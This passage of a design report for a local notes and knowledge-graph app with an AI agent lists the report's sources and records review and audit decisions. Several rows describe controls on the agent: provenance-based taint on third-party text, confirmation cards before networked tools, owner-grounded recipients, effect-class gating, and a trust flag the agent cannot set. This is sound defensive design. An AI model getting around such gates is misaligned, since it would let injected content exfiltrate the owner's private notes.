Obsidian: [help index of core plugins](https://obsidian.md/help/plugins), [graph](https://obsidian.md/help/plugins/graph), [links](https://obsidian.md/help/links), [embeds](https://obsidian.md/help/embeds), [properties](https://obsidian.md/help/properties), [backlinks](https://obsidian.md/help/plugins/backlinks), [file recovery](https://obsidian.md/help/plugins/file-recovery), [import](https://obsidian.md/help/import), [Bases](https://obsidian.md/help/bases); help source repo `obsidianmd/obsidian-help` at `dfcde45808a911f65e64de4337eb9d479a8d51bc`; [community plugin registry](https://raw.githubusercontent.com/obsidianmd/obsidian-releases/master/community-plugins.json) and [stats](https://raw.githubusercontent.com/obsidianmd/obsidian-releases/master/community-plugin-stats.json); Obsidian 1.15.1 (2026-11-12).

Graph memory and retrieval: [Zep / Graphiti, arXiv 2501.13956](https://arxiv.org/abs/2501.13956); [graphiti releases](https://github.com/getzep/graphiti/releases); [GraphRAG, arXiv 2404.16130](https://arxiv.org/abs/2404.16130); [LazyGraphRAG](https://www.microsoft.com/en-us/research/blog/lazygraphrag-setting-a-new-standard-for-quality-and-cost/); [LightRAG, arXiv 2410.05779](https://arxiv.org/abs/2410.05779); [HippoRAG 2, arXiv 2502.14802](https://arxiv.org/abs/2502.14802); [LongMemEval, arXiv 2410.10813](https://arxiv.org/abs/2410.10813); [Mem0 v2.0.0](https://github.com/mem0ai/mem0/releases/tag/v2.0.0); [Mem0 paper, arXiv 2504.19413](https://arxiv.org/abs/2504.19413); [GAAMA, arXiv 2603.27910](https://arxiv.org/abs/2603.27910); [GraphRAG-Bench, arXiv 2506.05690](https://arxiv.org/abs/2506.05690); [RAG vs GraphRAG, arXiv 2502.11371](https://arxiv.org/abs/2502.11371).

Graph drawing: [d3-force](https://d3js.org/d3-force/simulation); [ForceAtlas2](https://doi.org/10.1371/journal.pone.0098679); [Neo4j Bloom Slicer](https://neo4j.com/docs/bloom-user-guide/current/bloom-tutorial/slicer/).

Engines and libraries: [mlx-swift-lm `ChatSession.swift` at 3.33.0](https://github.com/ml-explore/mlx-swift-lm/blob/3.33.0/Libraries/MLXLMCommon/ChatSession.swift) and [at 3.31.4](https://github.com/ml-explore/mlx-swift-lm/blob/3.31.4/Libraries/MLXLMCommon/ChatSession.swift); [swift-markdown](https://github.com/swiftlang/swift-markdown).

Repository (read only): `CLAUDE.md`, `DESIGN.md`, `docs/research/00-synthesis.md`, `06-agent-graph.md`, `gap-context-graph-value-eval.md`, `gap-cleanup-model-hot-path.md`, `gap-local-data-protection.md`, `gap-whole-stack-budget-min-hardware.md`, `gap-local-llm-agent-summary-eval.md`, `gap-mcp-host-real-world.md`, `App/Halo.entitlements`.

Owner's CoffeeGPT specs (read only): `coffee-chat/openspec/specs/{ai-assistant-page, chat-thinking-timeline, ai-chat-tool-chain, chat-action-auto-run, background-chat-turns, chat-layout-primitives, document-agent-tools}/spec.md`.

Working files (session scratchpad `brain/`, may be deleted): `00-OWNER-ADDENDUM-READ-FIRST.md`, `brain-scope.md`, `graphrag.md`, `graphview.md`, `obsidian.md`, `coffeegpt-agent.md`, `design.md` (the full design, with section 12 recording every review decision), `synthesis-amendments.md`; benchmarks `bench/graphbench.swift`, `bench/cgprobe.swift`, `bench/filterbench.swift`, `bench/gitwrite.swift`, `bench/results.txt`, `bench/density/extract3.py` with outputs and `recall-grades.json`; the first extraction bench in the sibling `brain-bench/` folder (`extract.py`, `extract2.py`, `grade.py`, synthetic meetings `notes/m1.txt` to `m3.txt`).

Licenses: no third-party code was copied. Graphiti, Mem0, Cognee, LightRAG, Grape, Templater (AGPL-3.0) and Omnisearch (GPL-3.0) were studied for technique only; JSON Canvas (MIT) and swift-markdown (Apache-2.0) are safe to use.

---

## 15. Review revisions (2026-12-02)

Three reviewers (feasibility, product, privacy and security) returned 30 findings. All blocking and important findings were applied; none was rejected. Four were applied with a modification, each backed by a measurement or a dependency:

| Finding | Modification | Basis |
|---|---|---|
| Layer D cost undercounted about 2x | direction confirmed, magnitude corrected: 110 to 180 s per meeting hour (not 170 to 200 s), because a meeting window holds about 0.7k transcript tokens, not 0.5k; the suggested alternative (double windows) was measured and refuted on recall | section 6.3 |
| Pause the GPU at about 50 ms granularity | about 100 ms, calibrated per chip, plus no new submission while dictating (the 2026-12-03 audit replaced this with closed-loop steps of about 80 ms, section 9.2) | in-flight work only has to drain before the earliest push-to-talk release (300 ms hold) |
| Base-chip multipliers 4x to 8x everywhere | 4x to 8x for GPU- and bandwidth-bound work; 1.5x to 2x for single-thread CPU work | P-core speed differs far less than GPU and bandwidth |
| Layer D suggestions on by default on 32 GB and up | gated by the per-Mac calibration instead of RAM (the audit added a passing G9 run per chip class, section 6.4) | 32 GB base-chip Macs would spend 7 to 24 minutes per meeting hour |

Also: the first-run sheet is split between `add-notes-vault` (vault import) and `add-knowledge-graph` (Calendar history, Contacts), because the backfill writes tables that exist only from the latter; the recovery-key check is required before the first note only when onboarding skipped it; bulk additive changes over a selector the owner stated (for example tagging 48 notes) stay additive, because the addendum names exactly that case as one Undo.

Main changes from the review, by area: taint propagation and the additive-versus-destructive gate with bound proposals (section 8.3); Calendar, Contacts and Mirror writes reclassified as external effects; snippets and dictionary as control-plane writes; three-way-merge Undo, pinned agent history and section storage (section 4); attachments backed up, Export everything, the derived-data registry, Redact and content-free notifications (section 10); the remote-resource rule (section 3.4); A4 and Review edits (section 8.4); voice into the brain (section 8.5); the first-run sheet and Calendar backfill (section 5.4); Ask decoupled from the graph view (section 12.1); G0 and G9 redefined (sections 9.2, 11); Corpus R kept out of CI (sections 10, 11); Thorough without a reranker and the 27B as an explicit swap (section 8.1).

### 15.1 Independent audit (2026-12-03)

A second, independent audit read the revised design through feasibility, product, privacy-and-security and simplicity lenses. All 36 confirmed findings were applied. The scratchpad working file `brain/design.md` (not in the repository) records each decision in its section 12, "Independent audit (2026-12-03)"; the table after this paragraph is the durable record in the repository. The changes in this report: G0 became `make g0`, built in change 11 and run before merge by every change that adds background work, with closed-loop GPU steps instead of a one-shot calibration (sections 0, 9.2, 11); the 0.7k extraction window is a provisional default because window and cap were confounded, and layer D moved to its own change under one rule (sections 0, 6.3, 6.4); graph tables arrive with the notes editor, the editor ships source mode first with live preview in its own change, and Mirror and the Connected vault moved to `add-linked-vault` (sections 3, 5.2, 12.1); history became a bare-packfile git export with no Mirror git history, purges override Undo pins and messages are templates (sections 4, 10); taint is stored as run lists and follows pastes by provenance, writes are classed by effect, grants are bound to one destination, networked MCP tools are decided from verifiable facts, and recipients must be owner-grounded (sections 2.2, 8.2, 8.3); the graph hides only the owner by default, keeps one node per calendar series and settles Strata on window commit (sections 5, 7); the external engine, text services and vault path policy were added to privacy (section 10); Q2, Q3, PPR in auto-context and "As known on" are Later; the sidebar has no Timeline section (sections 2.3, 12.2).

Every confirmed finding, with its decision and where it landed (sections of this report; "synthesis" names the decision, section or row in [00-synthesis.md](00-synthesis.md)):

| Id | Lens | Decision | Where it landed |
|---|---|---|---|
| FP1 | feasibility | Applied, merged with S8: `make g0` is built in change 11; 13 adds the GPU conditions; every change that adds background work runs it on the M4 Max before merge; 25 only schedules it; the base-chip arm must pass before `release/0.1.0` | 9.2, 11, 12.1; synthesis D21, R29, rows 11, 13, 25 |
| FP2 | feasibility | Applied: closed-loop step sizing (about 80 ms per step, 16 to 512 tokens), seeded by a per-chip calibration with a discarded warm-up pass; one signpost per step | 9.2; synthesis D9, row 13 |
| FP3 | feasibility | Applied with S1's placement: `graph_node`, `edge` and `edge_evidence` arrive in 15a with layer A note edges, backlinks and As of links; 17 writes layer C into them; 18a adds entities and layers B and E | 5.2, 12.1; synthesis rows 15a, 17, 18a |
| FP4 | feasibility | Applied: Strata y follows the committed window (a drag only filters; positions settle on commit); Play fixes y at the Play window's end; new budget row for brush commit to settled Strata | 7.2, 7.3, 7.4; synthesis D28, section 7 |
| FP5 | feasibility | Applied with S3's ownership: `section_seen` (9a) gives sections a first-written time; closed chunks of retained earlier versions (FTS only, queried on history cues, As of or "Include earlier versions") land in 18 | 4.1, 6.2; synthesis rows 9a, 18 |
| FP6 | feasibility | Applied, merged with S5: the git history export is a bare repository with one packfile and an idx v2, with an acceptance test at 10k notes and 50k versions; no git history in the Mirror | 4.3; synthesis D27, row 15b |
| FP7 | feasibility | Applied: the 0.7k-token window is a provisional default because window and cap are confounded; `edgeCap` is a parameter; the re-run, constrained decoding and G9 on the shipping path move to 19b | 6.3, 6.4, 11; synthesis row 19b |
| FP8 | feasibility | Applied: the graph first-frame budget names its parts (SQL load, snapshot build, first draw), with a resident snapshot built at the first idle moment | 7.2, 7.4; synthesis row 19a |
| FP9 | feasibility | Applied: 15a ships styled source mode and a Reading view gated at typing p95 under 16 ms with a per-keystroke rule; live preview is its own change, 15c, and nothing depends on it | 3.3, 12.1; synthesis D26, rows 15a, 15c |
| FP10 | feasibility | Applied: taint is a run list per note version, carried through three-way merge and the editor; typed characters are first-party; clearing a block takes "Mark as my own writing", which the agent cannot call | 4.1, 8.3; synthesis D31, rows 9a, 15a |
| P1 (product) | product | Applied: coverage rule (every journaled write the owner UI can make has an agent tool, except a listed floor) enforced by a unit test; missing write tools added; templates journaled | 8.2; synthesis D13, 2.6, row 19 |
| P2 (product) | product | Applied, merged with S2: 19a depends on 18a only; the Ask and graph hand-off is the new row 19c | 7.3, 12.1; synthesis rows 19a, 19, 19c |
| P3 (product) | product | Applied: only the owner node is hidden by default; frequent attendees stay visible with weak edges culled until hover; "Hide hubs" is an opt-in chip | 7.3; synthesis D28, row 19a |
| P4 (product) | product | Applied: one Event node per calendar series, Meeting to Event identity (`OCCURRENCE_OF`), shapes for Event, Action item and Place, edge type and validity on hover | 5.1, 7.3; synthesis D28, rows 16, 18a, 19a |
| P5 (product) | product | Applied with one correction: the full-autonomy switch lives in Settings › Agent and the Ask first-open sheet, never in dictation onboarding; trust copy is conditional; "Paused while you dictate" stays | 8.2, 12.2; synthesis row 19, R39 |
| P7 (product) | product | Applied: the import door is "Import Markdown notes", which covers Apple Notes' per-note Markdown export on macOS 26; the first-run sheet links "Bring in Apple Notes" | 2.2, 3.2, 5.4; synthesis D26, row 15b |
| P1 (privacy) | privacy and security | Applied (blocking), merged with S10: "networked" is decided from verifiable facts, never from `readOnlyHint` or `openWorldHint`; every networked MCP call is an external effect; a tainted turn never reaches a networked tool without a card | 8.2, 8.3; synthesis D13, 2.6, 8 item 2 |
| P2 (privacy) | privacy and security | Applied: `entity_email` with source and a confirmed flag; `resolve_recipient` returns only owner-grounded addresses, anything else as a card with the address and its source | 5.2, 8.2, 8.3, 10; synthesis D31, rows 18a, 19 |
| P3 (privacy) | privacy and security | Applied: the host computes effect classes (additive, overwrite, destructive, control-plane, external) from the change set, with a static per-tool table and a unit test; tainted layer C edges never auto-close owner edges | 5.1, 8.3; synthesis D13, D31, 2.6 |
| P4 (privacy) | privacy and security | Applied: taint by provenance, not length; text pasted or dropped from outside Halo is third-party unless marked "Mine" and never supplies `intent_ref` or control arguments | 2.2, 8.3; synthesis D31, 2.6, rows 15a, 19 |
| P5 (privacy) | privacy and security | Applied: one vault path policy (filename mapping, `O_NOFOLLOW_ANY` writes under a root descriptor, a manifest, git tree-entry validation) with hostile-name tests | 3.2, 10; synthesis D26, rows 15b, 15d |
| P6 (privacy) | privacy and security | Applied: purge overrides every Undo pin; change-set messages are templates rendered from live titles; one Undo horizon; Calendar and Contacts Undo for 30 days; a purge test greps every table | 4.1, 10; synthesis D27, 8 item 4, row 9a |
| P7 (privacy) | privacy and security | Applied: the external engine counts as leaving this Mac (blocked by Offline, never auto-selected, `-cloud` ids refused, "leaves this Mac: unverified") | 10, 12.1; synthesis D11, 8 item 2, row 14 |
| P8 (privacy) | privacy and security | Applied with one placement change: `HaloTextView` (Writing Tools, Look Up, Translate and Services off by default, Halo's own HTML paste converter, `isRestorable = false`) lives in `HaloUI`, because `HaloNotes` has no UI | 10, 12.1; synthesis 8 item 12, row 15a |
| P9 (privacy) | privacy and security | Applied: "Ask once per destination in this conversation" uses in-memory grants bound to one destination, expiring after 60 idle minutes or a relaunch, never inherited by branches or background turns | 8.2; synthesis D13, 2.6, row 19 |
| P10 (privacy) | privacy and security | Applied, merged with S5: the scheduled export is sealed to a public key derived from the recovery key, so Halo can write it but cannot read it | 10; synthesis 8 item 11, row 15b |
| S1 | simplicity | Applied with FP3's placement: graph core tables in 15a; the Connected vault indexes FTS and layer A only until 18 and 18a; 18a seeds entities at first launch; 18 embeds earlier content in the background | 5.2, 5.4, 12.1; synthesis rows 15a, 15d, 18, 18a |
| S2 | simplicity | Applied, merged with P2: layer D, `claim`, suggested edges and G9 move to 19b; 19 and 19a depend only on 18a; G7 and G8 are Later | 6.4, 11, 12.1; synthesis D14, rows 18a, 19, 19a, 19b |
| S3 | simplicity | Applied: 9a is the journal core; the editor bridge and attachments go to 15a, Export everything to 15b, the meeting-audio exception to 16, Redact to 17, the Undo turn button to 19 | 4.1, 12.1; synthesis rows 9a, 15a, 15b, 16, 17, 19 |
| S4 | simplicity | Applied: `change` rows reference note versions; ref counts and thinning expire owner change sets; Review edits' per-hunk revert is the journal's three-way-merge Undo; summaries are versioned through the journal | 4.1, 4.2, 8.4; synthesis D27, row 17 |
| S5 | simplicity | Applied: no Mirror git history in v1; git history is a checkbox on the export; Mirror and the Connected vault move to 15d after the folder-access spike; plaintext leaves only through doors the owner opens | 3.2, 4.3, 10; synthesis D26, 8 item 3, rows 15b, 15d |
| S6 | simplicity | Applied: one layer D rule (never on 8 GB; on 16 GB and up only with a calibration of at most 5 minutes per meeting hour and a passing G9 run for the chip class); `claim` is staging only, never displayed | 0, 6.4; synthesis D14, row 19b |
| S7 | simplicity | Applied with S2's choice for G7: claim keys, entity-scoped expansion, PPR in auto-context and "As known on" are Later; G8 belongs to the Later change | 6.1, 6.2, 11; synthesis D14 |
| S8 | simplicity | Applied, merged with FP1: the harness is built in change 11, and the per-change merge rule covers every change that adds background work | 9.2; synthesis D21, R29, rows 11, 13, 25 |
| S9 | simplicity | Applied: no-field dictation to Today is a must in 15a; 21a keeps the bar target, Command Mode ASK and the allowlist offer | 8.5, 12.1; synthesis 5.1 must 20, rows 15a, 21a |
| S10 | simplicity | Applied, merged with privacy P1 and P4: MCP and web results and Contacts are third-party, pastes are tainted by provenance, MCP taint stays by server, and MCP reads default to the grant | 8.2; synthesis D13, D31 |

Of the eight optional nits, six were applied (FP11, product P8, P9, privacy P11, P12 and S12; three of them in part) and two were not (product P10, keeping the opt-in 27B swap; S11, which conflicted with FP10).
